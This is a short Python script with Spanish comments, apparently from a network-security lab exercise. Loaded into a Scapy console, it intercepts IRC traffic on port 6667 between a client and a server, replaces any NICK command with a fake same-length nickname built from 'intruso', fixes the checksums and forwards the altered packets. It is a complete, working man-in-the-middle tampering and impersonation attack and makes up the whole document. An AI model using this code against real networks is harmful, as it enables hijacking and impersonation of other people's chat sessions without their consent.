# mod_nick.py - MOD2: cualquier NICK -> apodo falso del mismo largo (suplantacion).
# Se CARGA dentro de la consola de Scapy, despues de definir a mano:
#   >>> cli, srv = "172.20.0.20", "172.20.0.10"
#   >>> mc, ms = getmacbyip(cli), getmacbyip(srv)
#   >>> yo = get_if_hwaddr(conf.iface)
# y luego:
#   >>> exec(open("mod_nick.py").read())

def mod_nick(p):
    if not (p.haslayer(IP) and p.haslayer(TCP)) or p[Ether].src == yo:
        return
    dst = ms if p[IP].dst == srv else (mc if p[IP].dst == cli else None)
    if dst is None:
        return
    if p.haslayer(Raw) and p[Raw].load.startswith(b"NICK "):
        nick = p[Raw].load[5:].split(b"\r")[0].split(b" ")[0]
        falso = (b"intruso" * 4)[:len(nick)]        # mismo largo que el original
        c = p[Raw].load.replace(nick, falso, 1)
        print("ORIG:", p[Raw].load, "-> MOD:", c)
        p[Raw].load = c
        del p[IP].len, p[IP].chksum, p[TCP].chksum
    sendp(Ether(dst=dst) / p[IP], verbose=0)

print("[*] MOD2 NICK -> apodo falso activa. Ctrl+C para detener.")
sniff(filter="tcp port 6667", prn=mod_nick, store=0)
